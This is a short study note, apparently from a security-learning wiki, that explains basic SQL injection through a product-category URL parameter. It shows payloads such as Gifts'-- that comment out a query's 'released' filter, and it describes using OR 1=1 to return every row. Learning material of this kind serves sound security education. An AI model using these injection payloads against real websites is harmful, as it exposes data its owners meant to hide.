- Example query built from a URL param:
```bash
# The url
https://site.com/products?category=Gifts

# The backend sql
-> SELECT * FROM products WHERE category = 'Gifts' AND released = 1
# `released = 1` hides unreleased products from normal users
```
**Comment out the rest of the query** — `--` is a SQL comment

```bash
https://site.com/products?category=Gifts'--
# The backend will be
-> SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
# `AND released = 1` is now commented out, so unreleased products show too
```

**Pull everything, even categories we don't know exist**
- `1=1` is always true, so every row matches regardless of category

See [[01 - SQL Injection Fundamentals]] for the `OR 1=1` warning about UPDATE/DELETE queries.